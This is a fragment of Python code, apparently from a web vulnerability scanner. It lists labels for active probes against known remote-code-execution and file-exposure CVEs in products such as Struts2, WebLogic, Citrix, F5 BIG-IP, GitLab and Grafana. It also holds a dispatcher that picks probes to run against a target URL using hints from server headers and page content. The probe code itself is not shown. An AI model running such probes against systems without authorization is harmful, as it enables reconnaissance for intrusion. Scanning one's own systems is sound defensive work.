    'struts2': 'Apache Struts2 OGNL RCE (CVE-2017-5638)',
    'weblogic': 'Oracle WebLogic wls-wsat RCE (CVE-2017-10271)',
    'spring_actuator': 'Spring Boot Actuator heapdump/env exposure (RCE/secret leak)',
    'laravel_ignition': 'Laravel Ignition debug RCE (CVE-2021-3129)',
    'citrix': 'Citrix ADC/Gateway traversal -> RCE (CVE-2019-19781)',
    'f5_bigip': 'F5 BIG-IP TMUI unauth RCE (CVE-2020-5902)',
    'metabase': 'Metabase pre-auth RCE via setup-token (CVE-2023-38646)',
    'gitlab': 'GitLab ExifTool unauth RCE (CVE-2021-22205)',
    'grafana_lfi': 'Grafana plugin path-traversal LFI (CVE-2021-43798)',
    'cloud_buckets': 'Open cloud buckets (S3 / GCS / Azure Blob listing)',
}


def available_checks() -> List[Dict[str, str]]:
    """Return the selectable vuln checks (id + label) for the UI."""
    return [{'id': name, 'label': PROBE_LABELS.get(name, name)} for name, _ in PROBES]


def run_active_probes(base_url: str, server_header: str = '', page_title: str = '',
                      page_body: str = '', enabled=None) -> List[Dict[str, Any]]:
    """
    Run targeted CVE probes against a URL.
    Uses server_header, page_title, and page_body as hints to skip probes
    that clearly don't apply, reducing unnecessary requests.

    `enabled` controls which checks run:
      * None  -> run all probes (default)
      * set/list of probe ids -> run only those
      * empty collection -> run none
    """
    results = []
    combined_context = f'{server_header} {page_title} {page_body}'.lower()

    for probe_name, probe_fn in PROBES:
        if enabled is not None and probe_name not in enabled:
            continue
        # Always run .env and WordPress probes (very common)
        if probe_name in ('env_files', 'wordpress'):
            try:
                found = probe_fn(base_url)
                results.extend(found)
            except Exception:
                pass
            continue

        # For product-specific probes: only run if we have hints it might apply
        hints = {
            'ivanti': ['ivanti', 'pulse secure', 'juniper'],
            'panos': ['pan-os', 'palo alto', 'globalprotect', 'panorama'],
            'ofbiz': ['ofbiz', 'apache ofbiz'],
            'jenkins': ['jenkins', 'hudson'],
            'crushftp': ['crushftp'],
            'nextjs': ['next.js', '_next/'],
            'confluence': ['confluence', 'atlassian'],
        }

        relevant_hints = hints.get(probe_name, [])
        if relevant_hints and not any(h in combined_context for h in relevant_hints):
            continue

        try:
            found = probe_fn(base_url)
            results.extend(found)
        except Exception:
            pass

    return results
